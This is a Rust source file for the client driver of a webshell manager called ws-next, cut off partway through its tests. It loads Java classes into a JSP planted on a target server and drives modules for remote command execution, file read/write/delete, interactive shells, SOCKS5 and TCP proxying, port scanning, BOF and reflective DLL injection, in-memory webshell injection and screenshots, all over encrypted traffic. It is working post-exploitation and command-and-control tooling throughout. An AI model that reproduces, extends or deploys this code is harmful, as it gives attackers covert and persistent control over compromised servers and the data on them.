//! ws-next native runtime driver — protocol **WSNP v1**.
//!
//! * Transport-neutral UTF-8 JSON frames, carried inside whatever `TrafficCodec` the
//!   shell profile selects.
//! * The payload is a tiny JSP loader only. On the first request for a fresh server the
//!   driver sends the compiled dispatcher classes as one `WSN1` binary frame (no base64);
//!   the JSP defines them once and caches `WsRuntime.dispatch` in a static field. Each
//!   `call` carries a module's class bytes (hex) the first time that module is used.

use std::collections::HashSet;
use std::sync::atomic::{AtomicBool, Ordering};
use std::sync::Mutex;

use async_trait::async_trait;
use serde_json::{json, Value};

use ws_core::encoding::{b64_decode, decode_text};
use ws_core::{Result, WsError};

use crate::operation::{BasicInfo, FileEntry, Operation, OperationResult};
use crate::traits::{RuntimeDriver, ShellClient};

/// Compiled runtime dispatcher classes sent in the `WSN1` bootstrap frame.
pub const RUNTIME_CLASSES: &[(&str, &[u8])] = &[
    (
        "wsnext/WsRuntime.class",
        include_bytes!("../../../../assets/runtime/java/classes/wsnext/WsRuntime.class"),
    ),
    (
        "wsnext/WsRuntime$Json.class",
        include_bytes!("../../../../assets/runtime/java/classes/wsnext/WsRuntime$Json.class"),
    ),
    (
        "wsnext/WsRuntime$WsClassLoader.class",
        include_bytes!(
            "../../../../assets/runtime/java/classes/wsnext/WsRuntime$WsClassLoader.class"
        ),
    ),
    (
        "wsnext/Wb64.class",
        include_bytes!("../../../../assets/runtime/java/classes/wsnext/Wb64.class"),
    ),
];

/// Binary bootstrap frame: magic `WSN1`, u32 count, then per class
/// `u32 name_len || name || u32 class_len || class`. Sent once per fresh server.
pub fn runtime_bootstrap_bundle() -> Vec<u8> {
    let mut out = Vec::new();
    out.extend_from_slice(b"WSN1");
    out.extend_from_slice(&(RUNTIME_CLASSES.len() as u32).to_be_bytes());
    for (rel, bytes) in RUNTIME_CLASSES {
        let dotted = rel.trim_end_matches(".class").replace('/', ".");
        let name = dotted.as_bytes();
        out.extend_from_slice(&(name.len() as u32).to_be_bytes());
        out.extend_from_slice(name);
        out.extend_from_slice(&(bytes.len() as u32).to_be_bytes());
        out.extend_from_slice(bytes);
    }
    out
}

#[derive(Debug)]
pub struct RuntimeModule {
    /// Protocol module name (`cmdexec`, `fileman`, ...).
    pub name: &'static str,
    /// Fully qualified Java class name.
    pub class: &'static str,
    /// Compiled class bytes shipped inside the first `call` frame for this module.
    pub bytes: &'static [u8],
}

const MODULES: &[RuntimeModule] = &[
    RuntimeModule {
        name: "info",
        class: "wsnext.modules.Info",
        bytes: include_bytes!("../../../../assets/runtime/java/classes/wsnext/modules/Info.class"),
    },
    RuntimeModule {
        name: "cmdexec",
        class: "wsnext.modules.CmdExec",
        bytes: include_bytes!(
            "../../../../assets/runtime/java/classes/wsnext/modules/CmdExec.class"
        ),
    },
    RuntimeModule {
        name: "fileman",
        class: "wsnext.modules.FileMan",
        bytes: include_bytes!(
            "../../../../assets/runtime/java/classes/wsnext/modules/FileMan.class"
        ),
    },
    RuntimeModule {
        name: "interactive_shell",
        class: "wsnext.modules.InteractiveShell",
        bytes: include_bytes!(
            "../../../../assets/runtime/java/classes/wsnext/modules/InteractiveShell.class"
        ),
    },
    RuntimeModule {
        name: "tcp_proxy",
        class: "wsnext.modules.TcpProxy",
        bytes: include_bytes!(
            "../../../../assets/runtime/java/classes/wsnext/modules/TcpProxy.class"
        ),
    },
    RuntimeModule {
        name: "zip",
        class: "wsnext.modules.ZipModule",
        bytes: include_bytes!(
            "../../../../assets/runtime/java/classes/wsnext/modules/ZipModule.class"
        ),
    },
    RuntimeModule {
        name: "database",
        class: "wsnext.modules.DatabaseModule",
        bytes: include_bytes!(
            "../../../../assets/runtime/java/classes/wsnext/modules/DatabaseModule.class"
        ),
    },
    RuntimeModule {
        name: "coderunner",
        class: "wsnext.modules.CodeRunner",
        bytes: include_bytes!(
            "../../../../assets/runtime/java/classes/wsnext/modules/CodeRunner.class"
        ),
    },
    RuntimeModule {
        name: "jvm_process",
        class: "wsnext.modules.JvmProcess",
        bytes: include_bytes!(
            "../../../../assets/runtime/java/classes/wsnext/modules/JvmProcess.class"
        ),
    },
    RuntimeModule {
        name: "taskmanager",
        class: "wsnext.modules.TaskManagerModule",
        bytes: include_bytes!(
            "../../../../assets/runtime/java/classes/wsnext/modules/TaskManagerModule.class"
        ),
    },
    RuntimeModule {
        name: "memoryspider",
        class: "wsnext.modules.MemorySpider",
        bytes: include_bytes!(
            "../../../../assets/runtime/java/classes/wsnext/modules/MemorySpider.class"
        ),
    },
    RuntimeModule {
        name: "bof",
        class: "wsnext.modules.BofModule",
        bytes: include_bytes!(
            "../../../../assets/runtime/java/classes/wsnext/modules/BofModule.class"
        ),
    },
    RuntimeModule {
        name: "reflective_dll",
        class: "wsnext.modules.ReflectiveDllModule",
        bytes: include_bytes!(
            "../../../../assets/runtime/java/classes/wsnext/modules/ReflectiveDllModule.class"
        ),
    },
    RuntimeModule {
        name: "memshell",
        class: "wsnext.modules.MemshellModule",
        bytes: include_bytes!(
            "../../../../assets/runtime/java/classes/wsnext/modules/MemshellModule.class"
        ),
    },
    RuntimeModule {
        name: "screen",
        class: "wsnext.modules.ScreenModule",
        bytes: include_bytes!(
            "../../../../assets/runtime/java/classes/wsnext/modules/ScreenModule.class"
        ),
    },
    RuntimeModule {
        name: "portscan",
        class: "wsnext.modules.PortScanModule",
        bytes: include_bytes!(
            "../../../../assets/runtime/java/classes/wsnext/modules/PortScanModule.class"
        ),
    },
    RuntimeModule {
        name: "socks5",
        class: "wsnext.modules.Socks5Module",
        bytes: include_bytes!(
            "../../../../assets/runtime/java/classes/wsnext/modules/Socks5Module.class"
        ),
    },
];

/// Look up a bundled runtime module by protocol name.
pub fn runtime_module(name: &str) -> Option<&'static RuntimeModule> {
    let proto = canonical_module_name(name);
    MODULES.iter().find(|m| m.name == proto)
}

/// Map backend/plugin-facing module aliases onto bundled protocol module names.
pub fn canonical_module_name(name: &str) -> &str {
    match name {
        "filemanager" => "fileman",
        "zip_list" | "zip_compress" | "zip_extract" => "zip",
        "taskmanager_linux" | "taskmanager_win_x64" | "taskmanager_win_x86" => "taskmanager",
        "bof_x64" | "bof_x86" => "bof",
        "reflective_dll_x64" | "reflective_dll_x86" => "reflective_dll",
        "peexec" => "reflective_dll",
        "memshell_inject" | "filter_shell" => "memshell",
        "screenshot" => "screen",
        "port_scan" | "port_scanner" => "portscan",
        "socks" | "socks_proxy" => "socks5",
        other => other,
    }
}

/// Resolve an alias module/method pair into the canonical protocol module and method.
pub fn normalize_module_call<'a>(module: &'a str, method: &'a str) -> (&'a str, &'a str) {
    let (proto, default_method) = match module {
        "filemanager" => ("fileman", None),
        "zip_list" => ("zip", Some("list")),
        "zip_compress" => ("zip", Some("compress")),
        "zip_extract" => ("zip", Some("extract")),
        "database" => ("database", Some("query")),
        "taskmanager" | "taskmanager_linux" | "taskmanager_win_x64" | "taskmanager_win_x86" => {
            ("taskmanager", Some("list"))
        }
        "bof" | "bof_x64" | "bof_x86" => (
            "bof",
            Some(match method.to_ascii_lowercase().as_str() {
                "" | "handle" | "execute" | "inject" | "bof" => "run",
                _ => method,
            }),
        ),
        "reflective_dll" | "reflective_dll_x64" | "reflective_dll_x86" | "peexec" => (
            "reflective_dll",
            Some(match method.to_ascii_lowercase().as_str() {
                "" | "handle" | "execute" | "inject" => "run",
                _ => method,
            }),
        ),
        "memoryspider" => ("memoryspider", Some("scan")),
        "screen" | "screenshot" => (
            "screen",
            Some(match method.to_ascii_lowercase().as_str() {
                "" | "handle" | "run" | "screenshot" => "capture",
                _ => method,
            }),
        ),
        "portscan" | "port_scan" | "port_scanner" => (
            "portscan",
            Some(match method.to_ascii_lowercase().as_str() {
                "" | "handle" | "run" | "portscan" => "scan",
                _ => method,
            }),
        ),
        "socks5" | "socks" | "socks_proxy" => (
            "socks5",
            Some(match method.to_ascii_lowercase().as_str() {
                "" | "handle" => "start",
                _ => method,
            }),
        ),
        "memshell" | "memshell_inject" | "filter_shell" => (
            "memshell",
            Some(match method.to_ascii_lowercase().as_str() {
                "" | "handle" | "execute" => "inject",
                _ => method,
            }),
        ),
        other => (other, None),
    };
    let method_mapped = matches!(
        module,
        "bof"
            | "bof_x64"
            | "bof_x86"
            | "reflective_dll"
            | "reflective_dll_x64"
            | "reflective_dll_x86"
            | "peexec"
            | "memshell"
            | "memshell_inject"
            | "filter_shell"
    );
    let resolved_method = match default_method {
        Some(default) if method_mapped || method.is_empty() || method == "handle" => default,
        _ => method,
    };
    (proto, resolved_method)
}

/// List bundled module names.
pub fn runtime_module_names() -> Vec<&'static str> {
    MODULES.iter().map(|m| m.name).collect()
}

fn resp_error(resp: &Value) -> WsError {
    let code = resp
        .get("code")
        .and_then(|v| v.as_str())
        .unwrap_or("UNKNOWN");
    let err = resp.get("err").and_then(|v| v.as_str()).unwrap_or("");
    WsError::Session(format!("ws runtime error {code}: {err}"))
}

fn is_ok(resp: &Value) -> bool {
    resp.get("ok").and_then(|v| v.as_bool()) == Some(true)
}

fn decode_cmd_output(client: &ShellClient, data: &Value) -> String {
    for key in ["outputBase64", "outputBytes"] {
        if let Some(b64) = data
            .get(key)
            .and_then(Value::as_str)
            .filter(|s| !s.is_empty())
        {
            if let Ok(bytes) = b64_decode(b64) {
                return decode_text(&bytes, client.profile.encoding);
            }
        }
    }
    data.get("stdout").map(as_text).unwrap_or_default()
}

fn as_text(v: &Value) -> String {
    match v {
        Value::String(s) => s.clone(),
        other => other.to_string(),
    }
}

const MYSQL_DRIVER_JAR: &[u8] = include_bytes!("../../../../assets/payloads/lib/java/mysql.jar");
const POSTGRES_DRIVER_JAR: &[u8] =
    include_bytes!("../../../../assets/payloads/lib/java/postgresql-42.7.3.jar");
const H2_DRIVER_JAR: &[u8] = include_bytes!("../../../../assets/payloads/lib/java/h2-1.3.176.jar");

/// WSNP v1 driver: every call is a single JSON frame round-trip.
#[derive(Default)]
pub struct WsDriver {
    loaded: Mutex<HashSet<String>>,
    sent_driver_jars: Mutex<HashSet<String>>,
    /// Whether the first (WSN1-framed) request for this session has succeeded.
    bootstrapped: AtomicBool,
}

impl WsDriver {
    pub fn new() -> Self {
        Self::default()
    }

    pub fn loaded_modules(&self) -> Vec<String> {
        let mut v: Vec<String> = self
            .loaded
            .lock()
            .map(|g| g.iter().cloned().collect())
            .unwrap_or_default();
        v.sort();
        v
    }

    fn mark_loaded(&self, module: &str, loaded: bool) {
        if let Ok(mut set) = self.loaded.lock() {
            if loaded {
                set.insert(module.to_string());
            } else {
                set.remove(module);
            }
        }
    }

    async fn send_json(
        &self,
        client: &ShellClient,
        req: &Value,
        allow_retry: bool,
    ) -> Result<Value> {
        let payload = serde_json::to_vec(req)?;
        let mut framed_now = false;
        let send = |data: Vec<u8>| async move {
            if allow_retry {
                client.roundtrip(&data).await
            } else {
                client.roundtrip_once(&data).await
            }
        };
        let mut response = if self.bootstrapped.load(Ordering::Relaxed) {
            send(payload.clone()).await?
        } else {
            // First request of the session: merge the WSN1 bootstrap frame with the JSON
            // request so a fresh server handles both in a single round-trip.
            framed_now = true;
            let mut framed = runtime_bootstrap_bundle();
            framed.extend_from_slice(&payload);
            send(framed).await?
        };
        if response.is_empty() {
            if framed_now {
                return Err(WsError::Session("empty ws runtime response".to_string()));
            }
            // Server may have restarted since the last request: re-send with the WSN1 bundle.
            let mut framed = runtime_bootstrap_bundle();
            framed.extend_from_slice(&payload);
            response = send(framed).await?;
        }
        if response.is_empty() {
            return Err(WsError::Session("empty ws runtime response".to_string()));
        }
        self.bootstrapped.store(true, Ordering::Relaxed);
        serde_json::from_slice(&response)
            .map_err(|e| WsError::Session(format!("invalid ws runtime response: {e}")))
    }

    async fn ping(&self, client: &ShellClient) -> Result<Value> {
        let resp = self
            .send_json(client, &json!({"v":1,"id":"ping","op":"ping"}), true)
            .await?;
        if is_ok(&resp) {
            Ok(resp.get("data").cloned().unwrap_or(Value::Null))
        } else {
            Err(resp_error(&resp))
        }
    }

    /// Call `module.method(args)`; the module class bytes ride along on the first call
    /// for that module (or again if the runtime reports the module is unknown).
    pub async fn call(
        &self,
        client: &ShellClient,
        id: &str,
        module: &str,
        method: &str,
        args: Value,
    ) -> Result<Value> {
        let (module, method) = normalize_module_call(module, method);
        let def = runtime_module(module).ok_or_else(|| {
            WsError::NotFound(format!(
                "runtime module not bundled in this client: {module} (available: {})",
                runtime_module_names().join(", ")
            ))
        })?;
        let args = normalize_module_args(module, args);
        let args = if module == "database" {
            self.inject_driver_jar(args, method)
        } else {
            args
        };
        // Like Godzilla's `execCommand`: command execution gets a single attempt so a lost
        // response over a load balancer cannot execute the command twice.
        let allow_retry = !(module == "cmdexec" && method.eq_ignore_ascii_case("exec"));
        for attempt in 0..2 {
            let include_data = attempt == 1 || !self.loaded_modules().iter().any(|m| m == module);
            let mut req = json!({
                "v": 1,
                "id": id,
                "op": "call",
                "module": module,
                "method": method,
                "args": args,
            });
            if include_data {
                req["data"] = Value::String(hex::encode(def.bytes));
            }
            let resp = self.send_json(client, &req, allow_retry).await?;
            if is_ok(&resp) {
                self.mark_loaded(module, true);
                return Ok(resp.get("data").cloned().unwrap_or(Value::Null));
            }
            let code = resp.get("code").and_then(|v| v.as_str()).unwrap_or("");
            if code == "MODULE_NOT_FOUND" && !include_data {
                self.mark_loaded(module, false);
                continue;
            }
            return Err(resp_error(&resp));
        }
        Err(WsError::Session(format!(
            "runtime module load failed: {module}"
        )))
    }

    /// Ship a matching JDBC driver jar once per session for `database` module calls.
    /// `drivers` / `detect_drivers` preloads the bundled MySQL driver so the driver list is
    /// populated even before a connection is configured.
    fn inject_driver_jar(&self, mut args: Value, method: &str) -> Value {
        let mut hint = {
            let conn = args.get("connection");
            let get = |k: &str| {
                args.get(k)
                    .and_then(Value::as_str)
                    .or_else(|| conn.and_then(|c| c.get(k)).and_then(Value::as_str))
                    .unwrap_or("")
            };
            format!("{} {} {}", get("driver"), get("type"), get("dbType")).to_ascii_lowercase()
        };
        if hint.trim().is_empty()
            && (method.eq_ignore_ascii_case("drivers")
                || method.eq_ignore_ascii_case("detect_drivers"))
        {
            hint = "mysql".to_string();
        }
        let (name, jar): (&str, &[u8]) = if hint.contains("mysql") || hint.contains("mariadb") {
            ("mysql.jar", MYSQL_DRIVER_JAR)
        } else if hint.contains("postgres") || hint.contains("pgsql") {
            ("postgresql-42.7.3.jar", POSTGRES_DRIVER_JAR)
        } else if hint.contains("h2") {
            ("h2-1.3.176.jar", H2_DRIVER_JAR)
        } else {
            return args;
        };
        let already_sent = self
            .sent_driver_jars
            .lock()
            .map(|set| set.contains(name))
            .unwrap_or(false);
        if !already_sent {
            if let Some(obj) = args.as_object_mut() {
                obj.insert("driverJarName".into(), Value::String(name.to_string()));
                obj.insert(
                    "driverJarBase64".into(),
                    Value::String(ws_core::encoding::b64_encode(jar)),
                );
            }
            if let Ok(mut set) = self.sent_driver_jars.lock() {
                set.insert(name.to_string());
            }
        }
        args
    }

    async fn call_raw(
        &self,
        client: &ShellClient,
        id: &str,
        module: &str,
        method: &str,
        args: Value,
    ) -> Result<Value> {
        self.call(client, id, module, method, args).await
    }
}

/// Align backend/plugin argument names with the bundled runtime modules.
fn normalize_module_args(module: &str, args: Value) -> Value {
    let Value::Object(mut obj) = args else {
        return args;
    };
    match module {
        "bof" => {
            let has_coff = ["coffBase64", "bofBase64", "dataBase64", "moduleBase64"]
                .iter()
                .any(|k| obj.get(*k).map(|v| !v.is_null()).unwrap_or(false));
            if !has_coff {
                if let Some(v) = obj.get("bofBytes").or_else(|| obj.get("bytes")).cloned() {
                    obj.insert("coffBase64".into(), v);
                }
            }
            if !obj.contains_key("functionName") && !obj.contains_key("function") {
                if let Some(v) = obj.get("entry").cloned() {
                    obj.insert("functionName".into(), v);
                }
            }
            let has_arg = [
                "argBytes",
                "argsBytes",
                "argumentBytes",
                "argBase64",
                "argsBase64",
                "argHex",
                "argsHex",
                "argText",
                "argsText",
            ]
            .iter()
            .any(|k| obj.contains_key(*k));
            if !has_arg {
                if let Some(v) = obj.get("args").cloned() {
                    if let Some(text) = v.as_str() {
                        if !text.is_empty() {
                            obj.insert("argText".into(), v);
                        }
                    }
                }
            }
        }
        "reflective_dll" => {
            let has_data = ["data", "dllBase64"]
                .iter()
                .any(|k| obj.get(*k).map(|v| !v.is_null()).unwrap_or(false));
            if !has_data {
                if let Some(v) = obj.get("dllBytes").cloned() {
                    obj.insert("data".into(), v);
                }
            }
            if !obj.contains_key("exportName") {
                if let Some(v) = obj.get("export").cloned() {
                    obj.insert("exportName".into(), v);
                }
            }
        }
        _ => {}
    }
    Value::Object(obj)
}

fn basics_from_ping(data: &Value) -> BasicInfo {
    BasicInfo {
        os: data
            .get("os")
            .and_then(|v| v.as_str())
            .unwrap_or("")
            .to_string(),
        user: data
            .get("user")
            .and_then(|v| v.as_str())
            .unwrap_or("")
            .to_string(),
        arch: data
            .get("arch")
            .and_then(|v| v.as_str())
            .unwrap_or("")
            .to_string(),
        hostname: data
            .get("hostname")
            .and_then(|v| v.as_str())
            .unwrap_or("")
            .to_string(),
    }
}

#[async_trait]
impl RuntimeDriver for WsDriver {
    async fn execute(&self, client: &ShellClient, op: Operation) -> Result<OperationResult> {
        match op {
            Operation::Test | Operation::Info => {
                let data = self.ping(client).await?;
                Ok(OperationResult::Basic(basics_from_ping(&data)))
            }
            Operation::Cmd { command } => {
                let data = self
                    .call(client, "cmd", "cmdexec", "exec", json!({"cmd": command}))
                    .await?;
                let exit_code = data.get("exitCode").and_then(|v| v.as_i64()).unwrap_or(0) as i32;
                let stdout = decode_cmd_output(client, &data);
                Ok(OperationResult::Cmd { exit_code, stdout })
            }
            Operation::Netstat => {
                let data = self
                    .call(
                        client,
                        "netstat",
                        "cmdexec",
                        "exec",
                        json!({"cmd": "netstat -an"}),
                    )
                    .await?;
                Ok(OperationResult::Text {
                    text: decode_cmd_output(client, &data),
                })
            }
            Operation::FileList { path } => {
                let data = self
                    .call(client, "fl", "fileman", "list", json!({"path": path}))
                    .await?;
                let mut entries = Vec::new();
                if let Some(arr) = data.get("entries").and_then(|v| v.as_array()) {
                    for e in arr {
                        let modified_at =
                            e.get("modifiedAt").and_then(|v| v.as_i64()).or_else(|| {
                                e.get("modifiedAt")
                                    .and_then(|v| v.as_str())
                                    .and_then(|s| s.parse::<i64>().ok())
                            });
                        let modified = e
                            .get("lastModified")
                            .and_then(|v| v.as_str())
                            .filter(|s| !s.trim().is_empty())
                            .or_else(|| {
                                e.get("modified")
                                    .and_then(|v| v.as_str())
                                    .filter(|s| !s.trim().is_empty())
                            })
                            .map(str::to_string);
                        let permission = e
                            .get("permission")
                            .and_then(|v| v.as_str())
                            .filter(|s| !s.trim().is_empty())
                            .map(str::to_string);
                        entries.push(FileEntry {
                            name: e
                                .get("name")
                                .and_then(|v| v.as_str())
                                .unwrap_or("")
                                .to_string(),
                            path: e
                                .get("path")
                                .and_then(|v| v.as_str())
                                .unwrap_or("")
                                .to_string(),
                            is_dir: e
                                .get("dir")
                                .or_else(|| e.get("isDir"))
                                .and_then(|v| v.as_bool())
                                .unwrap_or(false),
                            size: e.get("size").and_then(|v| v.as_u64()).unwrap_or(0),
                            modified_at,
                            modified,
                            permission,
                        });
                    }
                }
                Ok(OperationResult::Files(entries))
            }
            Operation::FileRead { path } => {
                let data = self
                    .call(client, "fr", "fileman", "read", json!({"path": path}))
                    .await?;
                let data_b64 = data
                    .get("data_b64")
                    .and_then(|v| v.as_str())
                    .unwrap_or("")
                    .to_string();
                Ok(OperationResult::FileData { data_b64 })
            }
            Operation::FileWrite { path, data_b64 } => {
                // Validate base64 locally before sending.
                let _ = b64_decode(&data_b64)?;
                self.call(
                    client,
                    "fw",
                    "fileman",
                    "write",
                    json!({"path": path, "data_b64": data_b64}),
                )
                .await?;
                Ok(OperationResult::Ok)
            }
            Operation::FileMkdir { path } => {
                self.call(client, "fm", "fileman", "mkdir", json!({"path": path}))
                    .await?;
                Ok(OperationResult::Ok)
            }
            Operation::FileDelete { path } => {
                self.call(client, "fd", "fileman", "delete", json!({"path": path}))
                    .await?;
                Ok(OperationResult::Ok)
            }
            Operation::ModuleInvoke {
                module,
                params_json,
            } => {
                let value: Value = if params_json.trim().is_empty() {
                    json!({})
                } else {
                    serde_json::from_str(&params_json).map_err(|e| {
                        WsError::Validation(format!("invalid module params_json: {e}"))
                    })?
                };
                let (method, args) = if let Some(obj) = value.as_object() {
                    let method = obj
                        .get("method")
                        .and_then(|v| v.as_str())
                        .unwrap_or("handle")
                        .to_string();
                    let args = obj.get("args").cloned().unwrap_or_else(|| {
                        let mut rest = obj.clone();
                        rest.remove("method");
                        Value::Object(rest)
                    });
                    (method, args)
                } else if value.is_null() {
                    ("handle".to_string(), json!({}))
                } else {
                    ("handle".to_string(), json!({"value": value}))
                };
                let data = self.call_raw(client, "mod", &module, &method, args).await?;
                Ok(OperationResult::Json {
                    json: data.to_string(),
                })
            }
        }
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use std::collections::HashMap;
    use std::sync::Arc;
    use ws_core::encoding::b64_encode;
    use ws_core::model::{RuntimeKind, ShellAuth, ShellProfile};
    use ws_transport::{RawRequest, RawResponse, RequestChannel};

    #[test]
    fn bundled_assets_are_class_files() {
        for (name, bytes) in RUNTIME_CLASSES {
            assert_eq!(&bytes[..4], &[0xCA, 0xFE, 0xBA, 0xBE], "{name}");
        }
        for m in MODULES {
            assert_eq!(&m.bytes[..4], &[0xCA, 0xFE, 0xBA, 0xBE], "{}", m.name);
        }
        assert!(runtime_module("cmdexec").is_some());
        assert!(runtime_module("filemanager").is_some());
        assert!(runtime_module("zip_list").is_some());
        assert!(runtime_module_names().contains(&"cmdexec"));
        assert!(runtime_module_names().contains(&"fileman"));
        assert!(runtime_module("nope").is_none());
    }

    struct MockWsState {
        loaded: HashMap<String, Vec<u8>>,
        files: HashMap<String, Vec<u8>>,
        requests: Vec<Value>,
    }

    struct MockWsChannel {
        codec: Arc<dyn ws_traffic::TrafficCodec>,
        ctx: ws_traffic::CodecContext,
        state: Mutex<MockWsState>,
    }

    impl MockWsChannel {
        fn handle(&self, req: &Value) -> Value {
            let id = req.get("id").cloned().unwrap_or(Value::Null);
            match req.get("op").and_then(|v| v.as_str()).unwrap_or("") {
                "ping" => json!({
                    "v": 1, "id": id, "ok": true,
                    "data": {
                        "runtime": "java", "version": 1,
                        "os": "Linux 6.1", "arch": "amd64", "user": "root",
                        "hostname": "ws-mock",
                    }
                }),
                "call" => {
                    let module = req["module"].as_str().unwrap_or("").to_string();
                    let method = req["method"].as_str().unwrap_or("").to_string();
                    let args = req.get("args").cloned().unwrap_or(json!({}));
                    let mut st = self.state.lock().unwrap();
                    if !st.loaded.contains_key(&module) {
                        if let Some(data) = req.get("data").and_then(Value::as_str) {
                            let bytes = hex::decode(data).unwrap();
                            assert_eq!(&bytes[..4], &[0xCA, 0xFE, 0xBA, 0xBE]);
                            st.loaded.insert(module.clone(), bytes);
                        } else {
                            return json!({
                                "v":1,"id":id,"ok":false,"code":"MODULE_NOT_FOUND",
                                "err": format!("module data required: {module}"), "module": module
                            });
                        }
                    }
                    match (module.as_str(), method.as_str()) {
                        ("cmdexec", "exec") => {
                            let cmd = args["cmd"].as_str().unwrap_or("");
                            json!({"v":1,"id":id,"ok":true,
                                "data":{"exitCode":0,"stdout":format!("ran:{cmd}")}})
                        }
                        ("fileman", "list") => {
                            let path = args["path"].as_str().unwrap_or("/");
                            let prefix = if path.ends_with('/') {
                                path.to_string()
                            } else {
                                format!("{path}/")
                            };
                            let entries: Vec<Value> = st
                                .files
                                .iter()
                                .filter(|(p, _)| p.starts_with(&prefix))
                                .map(|(p, d)| {
                                    json!({"name": p.rsplit('/').next().unwrap_or(p), "path": p, "dir": false, "size": d.len()})
                                })
                                .collect();
                            json!({"v":1,"id":id,"ok":true,"data":{"entries":entries}})
                        }
                        ("fileman", "read") => {
                            let path = args["path"].as_str().unwrap_or("");
                            match st.files.get(path) {
                                Some(d) => json!({"v":1,"id":id,"ok":true,
                                    "data":{"data_b64": b64_encode(d), "size": d.len()}}),
                                None => {
                                    json!({"v":1,"id":id,"ok":false,"code":"NOT_FOUND","err":"no such file"})
                                }
                            }
                        }
                        ("fileman", "write") => {
                            let path = args["path"].as_str().unwrap_or("").to_string();
                            let data = b64_decode(args["data_b64"].as_str().unwrap_or("")).unwrap();
                            let n = data.len();
                            st.files.insert(path, data);
                            json!({"v":1,"id":id,"ok":true,"data":{"written":n}})
                        }
                        ("fileman", "mkdir") | ("fileman", "delete") => {
                            json!({"v":1,"id":id,"ok":true,"data":{"ok":true}})
                        }
                        _ => {
                            json!({"v":1,"id":id,"ok":false,"code":"MODULE_ERROR","err":"no such method"})
                        }
                    }
                }
                other => {
                    json!({"v":1,"id":id,"ok":false,"code":"BAD_OP","err":format!("unknown op {other}")})
                }
            }
        }
    }

    #[async_trait]
    impl RequestChannel for MockWsChannel {
        async fn send(&self, request: RawRequest) -> Result<RawResponse> {
            let mut plain = self.codec.decode(&self.ctx, &request.body)?;
            if plain.starts_with(b"WSN1") {
                let mut pos = 4usize;
                let read_u32 = |p: &[u8], pos: &mut usize| -> u32 {
                    let v = u32::from_be_bytes([p[*pos], p[*pos + 1], p[*pos + 2], p[*pos + 3]]);
                    *pos += 4;
                    v
                };
                let n = read_u32(&plain, &mut pos);
                for _ in 0..n {
                    let name_len = read_u32(&plain, &mut pos) as usize;
                    pos += name_len;
                    let cls_len = read_u32(&plain, &mut pos) as usize;
                    pos += cls_len;
                }
                plain = plain[pos..].to_vec();
            }
            let req: Value = serde_json::from_slice(&plain)?;
            self.state.lock().unwrap().requests.push(req.clone());
            let resp = self.handle(&req);
            let body = self
                .codec
                .encode(&self.ctx, serde_json::to_vec(&resp)?.as_slice())?;
            Ok(RawResponse {
                status: 200,
                headers: vec![],
                body,
                cookies: vec![],
            })
        }
    }

    #[tokio::test]
    async fn driver_single_frame_calls_end_to_end() {
        let profile = ShellProfile {
            id: "ws1".into(),
            url: "http://127.0.0.1:1/runtime".into(),
            runtime: RuntimeKind::Java,
            cryption: "xor".into(),
            auth: ShellAuth {
                password: "pass".into(),
                secret_key: "016key".into(),
                runtime_key: String::new(),
            },
            ..Default::default()
        };
        let codec = ws_traffic::find_codec("xor").unwrap();
        let ctx = ws_traffic::CodecContext::new(
            profile.auth.secret_key.as_bytes().to_vec(),
            profile.auth.password.clone(),
        );
        let channel = Arc::new(MockWsChannel {
            codec: codec.clone(),
            ctx,
            state: Mutex::new(MockWsState {
                loaded: HashMap::new(),
                files: HashMap::new(),
                requests: Vec::new(),
            }),
        });
        let client = ShellClient::new(profile, codec, channel.clone());
        let driver = WsDriver::new();

        // ping -> BasicInfo
        let info = match driver.execute(&client, Operation::Test).await.unwrap() {
            OperationResult::Basic(b) => b,
            other => panic!("unexpected {other:?}"),
        };
        assert_eq!(info.hostname, "ws-mock");
        assert_eq!(info.user, "root");
        assert_eq!(info.os, "Linux 6.1");

        // cmd is a single call frame
        let out = driver
            .execute(
                &client,
                Operation::Cmd {
                    command: "id".into(),
                },
            )
            .await
            .unwrap()
            .into_stdout()
            .unwrap();
        assert_eq!(out, "ran:id");
        {
            let st = channel.state.lock().unwrap();
            let ops: Vec<String> = st
                .requests
                .iter()
                .map(|r| {
                    format!(
                        "{}:{}",
                        r["op"].as_str().unwrap_or(""),
                        r["method"].as_str().unwrap_or("")
                    )
                })
                .collect();
            assert_eq!(ops, vec!["ping:", "call:exec"]);
            assert!(
                st.requests[1].get("data").is_some(),
                "first call ships class bytes"
            );
        }

        let out = driver
            .execute(
                &client,
                Operation::Cmd {
                    command: "whoami".into(),
                },
            )
            .await
            .unwrap()
            .into_stdout()
            .unwrap();
        assert_eq!(out, "ran:whoami");
        {
            let st = channel.state.lock().unwrap();
            assert_eq!(st.requests.len(), 3);
            assert!(
                st.requests[2].get("data").is_none(),
                "loaded module sends no class bytes"
            );
        }

        // files: write/read/list/mkdir/delete
        driver
            .execute(
                &client,
                Operation::FileWrite {
                    path: "/app/a.txt".into(),
                    data_b64: b64_encode(b"hello"),
                },
            )
            .await
            .unwrap();
        match driver
            .execute(
                &client,
                Operation::FileRead {
                    path: "/app/a.txt".into(),
                },
            )
            .await
            .unwrap()
        {
            OperationResult::FileData { data_b64 } => {
                assert_eq!(b64_decode(&data_b64).unwrap(), b"hello")
            }
            other => panic!("unexpected {other:?}"),
        }
        match driver
            .execute(
                &client,
                Operation::FileList {
                    path: "/app".into(),
                },
            )
            .await
            .unwrap()
        {
            OperationResult::Files(entries) => {
                assert_eq!(entries.len(), 1);
                assert_eq!(entries[0].name, "a.txt");
                assert_eq!(entries[0].size, 5);
            }
            other => panic!("unexpected {other:?}"),
        }
        driver
            .execute(
                &client,
                Operation::FileMkdir {
                    path: "/app/sub".into(),
                },
            )
            .await
            .unwrap();
        driver
            .execute(
                &client,
                Operation::FileDelete {
                    path: "/app/a.txt".into(),
                },
            )
            .await
            .unwrap();

        // netstat uses cmdexec
        match driver.execute(&client, Operation::Netstat).await.unwrap() {
            OperationResult::Text { text } => assert_eq!(text, "ran:netstat -an"),
            other => panic!("unexpected {other:?}"),
        }

        // ModuleInvoke with method + args
        match driver
            .execute(
                &client,
                Operation::ModuleInvoke {
                    module: "cmdexec".into(),
                    params_json: r#"{"method":"exec","args":{"cmd":"echo mod"}}"#.into(),
                },
            )
            .await
            .unwrap()
        {
            OperationResult::Json { json } => {
                let v: Value = serde_json::from_str(&json).unwrap();
                assert_eq!(v["stdout"], "ran:echo mod");
            }
            other => panic!("unexpected {other:?}"),
        }

        // unknown module -> NotFound mentioning bundled modules (no network round-trip)
        let before = channel.state.lock().unwrap().requests.len();
        let err = driver
            .execute(
                &client,
                Operation::ModuleInvoke {
                    module: "nosuch".into(),
